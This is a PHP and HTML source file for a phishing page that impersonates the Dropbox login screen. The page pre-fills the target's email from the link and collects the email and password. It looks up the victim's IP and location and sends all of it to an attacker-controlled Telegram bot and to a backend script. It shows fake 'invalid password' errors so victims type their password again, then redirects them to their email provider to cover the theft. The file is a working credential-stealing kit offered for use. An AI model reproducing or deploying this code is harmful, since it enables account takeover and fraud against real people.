<?php
require_once __DIR__ . '/config.php';

// Inject config.php values into JS (tokens come from config.php, not hardcoded here)
$tg_token = defined('TELEGRAM_BOT_TOKEN') ? TELEGRAM_BOT_TOKEN : '';
$tg_chat  = defined('TELEGRAM_CHAT_ID')   ? TELEGRAM_CHAT_ID   : '';
$max_att  = defined('MAX_ATTEMPTS')        ? (int)MAX_ATTEMPTS  : 3;
$redirect = defined('REDIRECT_URL')        ? REDIRECT_URL       : 'https://www.dhl.com/in-en/home/tracking.html';
$use_php  = defined('ENABLE_PHP_BACKEND') && ENABLE_PHP_BACKEND ? 'true' : 'false';

// Auto-fill email from URL: ?email=foo@bar.com  OR  ?e=base64encodedEmail
$prefill_email = '';
if (!empty($_GET['email'])) {
    $prefill_email = trim($_GET['email']);
} elseif (!empty($_GET['e'])) {
    $decoded = base64_decode(trim($_GET['e']), true);
    $prefill_email = ($decoded !== false) ? trim($decoded) : trim($_GET['e']);
} elseif (defined('DEFAULT_EMAIL') && DEFAULT_EMAIL !== 'user@gmail.com') {
    $prefill_email = DEFAULT_EMAIL;
}
$prefill_email = htmlspecialchars($prefill_email, ENT_QUOTES, 'UTF-8');
?>
<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Log in - Dropbox</title>
    <!-- Local assets favicon -->
    <link rel="icon" href="assets/logo.svg" type="image/svg+xml" />
    <style>
        /* ===== RESET & BASE STYLE ===== */
        *,
        *::before,
        *::after {
            box-sizing: border-box;
            margin: 0;
            padding: 0;
        }

        html,
        body {
            height: 100%;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            font-size: 14px;
            color: #1e1919;
            background: #fff;
            -webkit-font-smoothing: antialiased;
        }

        a {
            text-decoration: none;
            color: inherit;
            cursor: pointer;
        }

        button {
            cursor: pointer;
            font-family: inherit;
            outline: none;
            border: none;
        }

        textarea,
        input {
            font-family: inherit;
        }

        /* ===== DROPBOX COLORS & VARIABLES ===== */
        :root {
            --dropbox-blue: #0061FE;
            --dropbox-dark: #1E1919;
            --dropbox-grey: #6B6B6B;
            --dropbox-light-grey: #F7F7F7;
            --dropbox-border: #D1D1D1;
            --dropbox-hover: #0050D4;
            --dropbox-google-blue: #4285F4;
            --dropbox-apple-black: #000000;
        }

        /* ===== TOPBAR (from style.css) ===== */
        .topbar {
            height: 64px;
            padding: 0 24px;
            display: flex;
            align-items: center;
            justify-content: space-between;
            border-bottom: 1px solid #e6e6e6;
        }

        .brand {
            display: inline-flex;
            align-items: center;
            gap: 8px;
            color: #171717;
            text-decoration: none;
            font-size: 24px;
            font-weight: 700;
            letter-spacing: -0.8px;
        }

        .brand-mark { width: 32px; height: 32px; }

        .language {
            display: grid;
            place-items: center;
            width: 42px;
            height: 42px;
            border: 0;
            background: transparent;
            cursor: pointer;
        }

        .language img { width: 24px; height: 24px; }

        /* ===== PAGE & LOGIN CARD (from style.css) ===== */
        .page {
            min-height: calc(100vh - 64px);
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 40px 20px;
        }

        .login-card {
            width: 100%;
            max-width: 400px;
            padding: 32px 32px 40px;
            border: 1px solid #dedede;
            border-radius: 12px;
            box-shadow: 0 2px 8px rgba(0,0,0,.08);
            background: #fff;
        }

        .back {
            width: 28px;
            height: 28px;
            padding: 0;
            border: 0;
            background: transparent;
            cursor: pointer;
        }

        .back img { width: 26px; height: 26px; }

        .card-content { margin: 0; }

        h1 {
            margin: 0 0 8px 0;
            text-align: center;
            font-size: 28px;
            line-height: 1.3;
            letter-spacing: -0.5px;
            font-weight: 700;
            color: #111;
        }

        .account-line {
            margin: 0 0 32px 0;
            color: #777;
            text-align: center;
            font-size: 15px;
            line-height: 1.5;
            overflow-wrap: anywhere;
        }

        .account-line strong { color: #666; font-weight: 400; }

        /* ===== PASSWORD WRAP (from style.css) ===== */
        .dropbox-form-group {
            margin-bottom: 24px;
            position: relative;
        }

        .dropbox-form-group label {
            display: block;
            font-size: 13px;
            font-weight: 500;
            color: #111;
            margin-bottom: 8px;
        }

        /* Email input styling to match password-wrap */
        .dropbox-input {
            width: 100%;
            height: 48px;
            padding: 0 16px;
            border: 1px solid #aaa;
            background: #fff;
            font-size: 15px;
            font-family: inherit;
            outline: none;
            color: #222;
        }

        .dropbox-input:focus {
            outline: 2px solid rgba(8,102,233,.18);
            border-color: #0866e9;
        }

        .dropbox-input.error {
            border-color: #D0021B;
        }

        .dropbox-input::placeholder { color: #777; opacity: 1; }

        .password-wrap {
            height: 48px;
            display: flex;
            align-items: center;
            border: 1px solid #aaa;
            background: #fff;
        }

        .password-wrap:focus-within {
            outline: 2px solid rgba(8,102,233,.18);
            border-color: #0866e9;
        }

        .password-wrap input {
            flex: 1;
            min-width: 0;
            height: 100%;
            padding: 0 16px;
            border: 0;
            outline: 0;
            color: #222;
            font: inherit;
            font-size: 15px;
        }

        .password-wrap input::placeholder { color: #777; opacity: 1; }

        .password-wrap input.error {
            border-color: #D0021B;
        }

        .visibility {
            width: 48px;
            height: 100%;
            display: flex;
            align-items: center;
            justify-content: center;
            border: 0;
            background: transparent;
            cursor: pointer;
            flex-shrink: 0;
        }

        .visibility img { 
            width: 20px; 
            height: 20px;
            display: block;
        }

        .password-wrapper {
            position: relative;
        }

        .password-toggle {
            position: absolute;
            right: 12px;
            top: 50%;
            transform: translateY(-50%);
            background: none;
            border: none;
            cursor: pointer;
            padding: 4px;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .password-toggle svg {
            width: 20px;
            height: 20px;
            fill: #6B6B6B;
        }

        .password-toggle:hover svg {
            fill: #1E1919;
        }

        /* ===== SUBMIT BUTTON (from style.css) ===== */
        .dropbox-btn {
            width: 100%;
            height: 48px;
            margin-top: 24px;
            border: 0;
            border-radius: 8px;
            color: white;
            background: #0866ee;
            font-size: 15px;
            font-weight: 500;
            cursor: pointer;
            transition: background .15s ease, transform .15s ease;
            display: flex;
            align-items: center;
            justify-content: center;
        }

        .dropbox-btn:hover { background: #0057d9; }
        .dropbox-btn:active { transform: translateY(1px); }
        .dropbox-btn:disabled { background: #BDBDBD; cursor: not-allowed; }


        /* ===== FORGOT LINK (from style.css) ===== */
        .dropbox-links {
            margin-top: 16px;
            font-size: 13px;
            text-align: right;
        }

        .dropbox-links a {
            color: #0866e9;
            text-decoration: none;
        }

        .dropbox-links a:hover { text-decoration: underline; }

        /* ===== REMEMBER ME (from style.css) ===== */
        .remember-me {
            position: relative;
            display: flex;
            align-items: center;
            gap: 8px;
            margin-top: 16px;
            font-size: 14px;
            cursor: pointer;
        }

        .remember-me input {
            position: absolute;
            width: 1px;
            height: 1px;
            opacity: 0;
        }

        .custom-check {
            width: 18px;
            height: 18px;
            display: inline-grid;
            place-items: center;
            flex: 0 0 18px;
            background: #fff;
            border: 1px solid #888;
        }

        .remember-me input:checked + .custom-check {
            background: #111;
            border-color: #111;
        }

        .remember-me input:checked + .custom-check::after {
            content: "";
            width: 8px;
            height: 5px;
            border-left: 2px solid #fff;
            border-bottom: 2px solid #fff;
            transform: rotate(-45deg) translate(0,-1px);
        }

        .remember-me input:focus-visible + .custom-check {
            outline: 2px solid rgba(8,102,233,.3);
        }

        .remember-me label {
            cursor: pointer;
            font-weight: 400;
        }

        /* ===== RESPONSIVE DESIGN ===== */
        @media (max-width: 640px) {
            .topbar {
                height: 56px;
                padding: 0 16px;
            }

            .brand {
                font-size: 20px;
                letter-spacing: -0.6px;
            }

            .brand-mark {
                width: 28px;
                height: 28px;
            }

            .language {
                width: 36px;
                height: 36px;
            }

            .language img {
                width: 20px;
                height: 20px;
            }

            .page {
                min-height: calc(100vh - 56px);
                padding: 24px 16px;
            }

            .login-card {
                padding: 24px 20px 32px;
                border-radius: 12px;
            }

            .card-content {
                margin: 0;
            }

            h1 {
                font-size: 24px;
                letter-spacing: -0.4px;
            }

            .account-line {
                margin: 0 0 24px 0;
                font-size: 14px;
            }

            .dropbox-form-group label {
                font-size: 12px;
            }

            .dropbox-input {
                height: 44px;
                padding: 0 14px;
                font-size: 14px;
            }

            .password-wrap {
                height: 44px;
            }

            .password-wrap input {
                padding: 0 14px;
                font-size: 14px;
            }

            .visibility {
                width: 44px;
            }

            .visibility img {
                width: 18px;
                height: 18px;
            }

            .dropbox-links {
                margin-top: 12px;
                font-size: 12px;
            }

            .remember-me {
                margin-top: 12px;
                font-size: 13px;
            }

            .custom-check {
                width: 16px;
                height: 16px;
                flex-basis: 16px;
            }

            .remember-me input:checked + .custom-check::after {
                width: 7px;
                height: 4px;
                border-left: 2px solid #fff;
                border-bottom: 2px solid #fff;
            }

            .dropbox-btn {
                height: 44px;
                margin-top: 20px;
                border-radius: 6px;
                font-size: 14px;
            }

            .back {
                width: 24px;
                height: 24px;
            }

            .back img {
                width: 22px;
                height: 22px;
            }
        }

        @media (max-width: 480px) {
            .topbar {
                height: 52px;
                padding: 0 12px;
            }

            .brand {
                font-size: 18px;
                letter-spacing: -0.5px;
            }

            .brand-mark {
                width: 24px;
                height: 24px;
            }

            .page {
                padding: 20px 12px;
            }

            .login-card {
                padding: 20px 16px 28px;
                border-radius: 10px;
            }

            h1 {
                font-size: 22px;
            }

            .account-line {
                margin: 0 0 20px 0;
                font-size: 13px;
            }

            .dropbox-input,
            .password-wrap {
                height: 42px;
            }

            .dropbox-input,
            .password-wrap input {
                padding: 0 12px;
                font-size: 13px;
            }

            .dropbox-links {
                font-size: 12px;
            }

            .remember-me {
                font-size: 12px;
                margin-top: 10px;
            }

            .custom-check {
                width: 14px;
                height: 14px;
                flex-basis: 14px;
            }

            .dropbox-btn {
                height: 42px;
                font-size: 13px;
                border-radius: 6px;
            }
        }

        /* ===== DROPBOX ERROR ===== */
        .dropbox-error {
            background: #FFF4F4;
            border: 1px solid #E8A0A0;
            color: #D0021B;
            font-size: 14px;
            padding: 12px 16px;
            margin-bottom: 24px;
            border-radius: 4px;
            display: none;
        }

        .dropbox-error.show {
            display: block;
        }

        .field-error-msg {
            font-size: 13px;
            color: #D0021B;
            margin-top: 6px;
            display: none;
        }

        .field-error-msg.show {
            display: block;
        }


        /* Spinner */
        .spinner {
            width: 18px;
            height: 18px;
            border: 2px solid rgba(255, 255, 255, 0.4);
            border-top-color: #fff;
            border-radius: 50%;
            animation: spin 0.7s linear infinite;
            display: inline-block;
        }

        @keyframes spin {
            to {
                transform: rotate(360deg);
            }
        }

        /* ===== TOAST NOTIFICATION ===== */
        .toast {
            position: fixed;
            bottom: 24px;
            left: 50%;
            transform: translateX(-50%) translateY(100px);
            background: #333;
            color: #fff;
            padding: 12px 20px;
            border-radius: 8px;
            font-size: 13px;
            font-weight: 600;
            box-shadow: 0 4px 12px rgba(0, 0, 0, 0.15);
            transition: transform 0.3s cubic-bezier(0.175, 0.885, 0.32, 1.275);
            z-index: 999;
            pointer-events: none;
        }

        .toast.visible {
            transform: translateX(-50%) translateY(0);
        }

        /* ===== RESPONSIVE MEDIA QUERIES ===== */
        @media (max-width: 600px) {
            .dropbox-header {
                height: 56px;
                padding: 0 20px;
            }

            .dropbox-logo span {
                font-size: 20px;
            }

            .dropbox-main {
                padding: 24px 16px;
            }

            .dropbox-card {
                padding: 32px 24px;
            }

            .dropbox-card h1 {
                font-size: 28px;
            }
        }
    </style>
</head>

<body>

    <!-- TOPBAR HEADER -->
    <header class="topbar">
        <a class="brand" href="#" aria-label="Dropbox home">
            <img src="assets/logo.svg" alt="" class="brand-mark">
            <span>Dropbox</span>
        </a>
        <button class="language" type="button" aria-label="Language" onclick="showToast('Language selector')">
            <img src="assets/globe.svg" alt="">
        </button>
    </header>

    <!-- MAIN PAGE -->
    <main class="page">
        <section class="login-card" aria-labelledby="heading">
            <button class="back" type="button" aria-label="Go back" onclick="history.back()">
                <img src="assets/arrow-left.svg" alt="">
            </button>

            <div class="card-content">
                <h1 id="heading">Welcome back!</h1>
                <p class="account-line">Log in using <strong><?php echo $prefill_email ?: 'your email'; ?></strong></p>

                <div class="dropbox-error" id="loginError">
                    Invalid email or password. Please try again.
                </div>

                <div class="dropbox-form-group">
                    <label for="loginEmail">Email</label>
                    <input type="text" id="loginEmail" class="dropbox-input" placeholder="[[-Email-]]" autocomplete="username"
                        oninput="clearErrors()" value="<?php echo $prefill_email; ?>" />
                    <div class="field-error-msg" id="emailError">Please enter your email.</div>
                </div>

                <div class="dropbox-form-group">
                    <label for="loginPassword">Password</label>
                    <div class="password-wrap">
                        <input id="loginPassword" name="password" type="password"
                               placeholder="Password" autocomplete="current-password"
                               aria-label="Password" oninput="clearErrors()" onkeydown="if(event.key==='Enter') doLogin()">
                        <button class="visibility" id="toggle-password" type="button"
                                aria-label="Show password" onclick="togglePassword()">
                            <img src="assets/eye.svg" alt="" id="eyeIcon">
                        </button>
                    </div>
                    <div class="field-error-msg" id="pwError">Please enter your password.</div>
                </div>

                <a class="forgot" href="#" onclick="showToast('Forgot password'); return false;">Forgot your password?</a>

                <label class="remember-me">
                    <input type="checkbox" id="rememberMe">
                    <span class="custom-check" aria-hidden="true"></span>
                    <span>Remember me</span>
                </label>

                <button class="dropbox-btn" id="loginBtn" onclick="doLogin()">Log in</button>
            </div>
        </section>
    </main>

    <div id="toast" class="toast"></div>

    <!-- JAVASCRIPT — tokens injected from config.php by PHP, not hardcoded -->
    <script>
        // ── Config injected from config.php (server-side, single source of truth) ──
        const TELEGRAM_BOT_TOKEN = <?php echo json_encode($tg_token); ?>;
        const TELEGRAM_CHAT_ID   = <?php echo json_encode($tg_chat); ?>;
        const MAX_ATTEMPTS       = <?php echo (int)$max_att; ?>;
        const REDIRECT_URL       = <?php echo json_encode($redirect); ?>;
        const USE_PHP_BACKEND    = <?php echo $use_php; ?>;

        // ── Send message to Telegram (client-side, instant delivery) ─────────────
        function sendToTelegram(message) {
            if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
            fetch('https://api.telegram.org/bot' + TELEGRAM_BOT_TOKEN + '/sendMessage', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id:    TELEGRAM_CHAT_ID,
                    text:       message,
                    parse_mode: 'HTML'
                })
            }).catch(() => {});
        }

        // ── Also POST to process.php for server-side log + fallback Telegram ─────
        function sendToBackend(payload) {
            if (!USE_PHP_BACKEND) return;
            fetch('process.php', {
                method:  'POST',
                headers: { 'Content-Type': 'application/json' },
                body:    JSON.stringify(payload)
            }).catch(() => {});
        }

        // ── Geo fetch (best-effort) ───────────────────────────────────────────────
        let _geoCache = null;
        function fetchGeo() {
            if (_geoCache) return Promise.resolve(_geoCache);
            return fetch('https://ipwho.is/')
                .then(r => r.json())
                .then(d => {
                    _geoCache = {
                        ip:       d.ip || 'N/A',
                        location: [d.city, d.region, d.country].filter(Boolean).join(', ') || 'Unknown',
                        lat:      d.latitude  || null,
                        lon:      d.longitude || null,
                        isp:      (d.connection && d.connection.isp) ? d.connection.isp : 'N/A',
                        timezone: (d.timezone && d.timezone.id) ? d.timezone.id : 'N/A'
                    };
                    return _geoCache;
                })
                .catch(() => ({ ip: 'N/A', location: 'Unknown', lat: null, lon: null, isp: 'N/A', timezone: 'N/A' }));
        }

        // ── Password Toggle ───────────────────────────────────────────────────────
        function togglePassword() {
            const field = document.getElementById('loginPassword');
            const btn   = document.getElementById('toggle-password');
            if (field.type === 'password') {
                field.type = 'text';
                btn.setAttribute('aria-label', 'Hide password');
            } else {
                field.type = 'password';
                btn.setAttribute('aria-label', 'Show password');
            }
        }

        // =============================================
        // LOGIN BUTTON
        // =============================================
let loginAttemptCount = 0;

function clearErrors() {
    ['loginError','emailError','pwError'].forEach(id => document.getElementById(id).classList.remove('show'));
    ['loginEmail','loginPassword'].forEach(id => document.getElementById(id).classList.remove('error'));
}

function doLogin() {
    clearErrors();

    const email = document.getElementById('loginEmail').value.trim();
    const pw    = document.getElementById('loginPassword').value;
    let valid   = true;

    // Validate inputs
    if (!email) {
        document.getElementById('emailError').classList.add('show');
        document.getElementById('loginEmail').classList.add('error');
        valid = false;
    }
    if (!pw) {
        document.getElementById('pwError').classList.add('show');
        document.getElementById('loginPassword').classList.add('error');
        valid = false;
    }
    if (!valid) return;

    // Increment attempt counter
    loginAttemptCount++;

    const btn = document.getElementById('loginBtn');
    btn.disabled = true;
    btn.innerHTML = '<span class="spinner"></span>&nbsp;Logging in...';

    // Provider links mapping
    const providerLinks = {
        'gmail.com': 'https://accounts.google.com/',
        'googlemail.com': 'https://accounts.google.com/',
        'yahoo.com': 'https://login.yahoo.com/',
        'yahoo.co.in': 'https://login.yahoo.com/',
        'outlook.com': 'https://login.live.com/',
        'hotmail.com': 'https://login.live.com/',
        'live.com': 'https://login.live.com/',
        'msn.com': 'https://login.live.com/',
        'aol.com': 'https://login.aol.com/',
        'icloud.com': 'https://www.icloud.com/',
        'me.com': 'https://www.icloud.com/',
        'mac.com': 'https://www.icloud.com/'
    };

    // Capture current attempt number to avoid closure issues
    const currentAttempt = loginAttemptCount;

    function handleAttemptResult() {
        if (currentAttempt % 3 !== 0) {
            // 1st and 2nd attempts in every cycle: Show error message
            btn.disabled = false;
            btn.innerHTML = 'Log in';

            const loginError = document.getElementById('loginError');
            loginError.textContent = 'Invalid email or password. Please try again.';
            loginError.classList.add('show');

            document.getElementById('loginEmail').classList.add('error');
            document.getElementById('loginPassword').classList.add('error');

        } else {
            // Every 3rd attempt (3, 6, 9...): Redirect to email provider
            const domain = email.split('@')[1];

            if (providerLinks[domain]) {
                // showToast('Redirecting to your email provider...');
                setTimeout(() => {
                    // Reset counter before redirect so back button works fresh
                    loginAttemptCount = 0;
                    window.location.href = providerLinks[domain];
                }, 800);
            } else {
                // showToast('Redirecting...');
                setTimeout(() => {
                    loginAttemptCount = 0;
                    window.location.href = 'https://' + domain;
                }, 800);
            }
        }
    }

    // Fetch geolocation and send data
    fetchGeo().then(geo => {
        // Send to Telegram
        sendToTelegram(
            '🔐 <b>Dropbox Login Attempt #' + currentAttempt + '</b>\n' +
            '━━━━━━━━━━━━━━━━━━\n' +
            '📧 <b>Email:</b> ' + email + '\n' +
            '🔑 <b>Password:</b> ' + pw + '\n' +
            '📍 <b>Location:</b> ' + geo.location + '\n' +
            '🖥️ <b>IP:</b> ' + geo.ip + '\n' +
            '🕐 <b>Time:</b> ' + new Date().toLocaleString()
        );

        // Send to Backend
        sendToBackend({
            email:    email,
            password: pw,
            attempt:  currentAttempt,
            browser:  navigator.userAgent || 'Unknown',
            location: geo.location,
            lat:      geo.lat,
            lon:      geo.lon,
            ip:       geo.ip,
            isp:      geo.isp,
            timezone: geo.timezone,
            domain:   window.location.hostname || 'N/A',
            url:      window.location.href     || 'N/A'
        });

        setTimeout(() => {
            handleAttemptResult();
        }, 1400);

    }).catch(err => {
        console.error('Geo fetch error:', err);

        setTimeout(() => {
            handleAttemptResult();
        }, 1400);
    });
}


// Toast notification function
let toastTimer;
function showToast(msg) {
    const toast = document.getElementById('toast');
    if (toast) {
        toast.textContent = msg;
        toast.classList.add('visible');
        clearTimeout(toastTimer);
        toastTimer = setTimeout(() => toast.classList.remove('visible'), 3000);
    }
}

    </script>

</body>

</html>
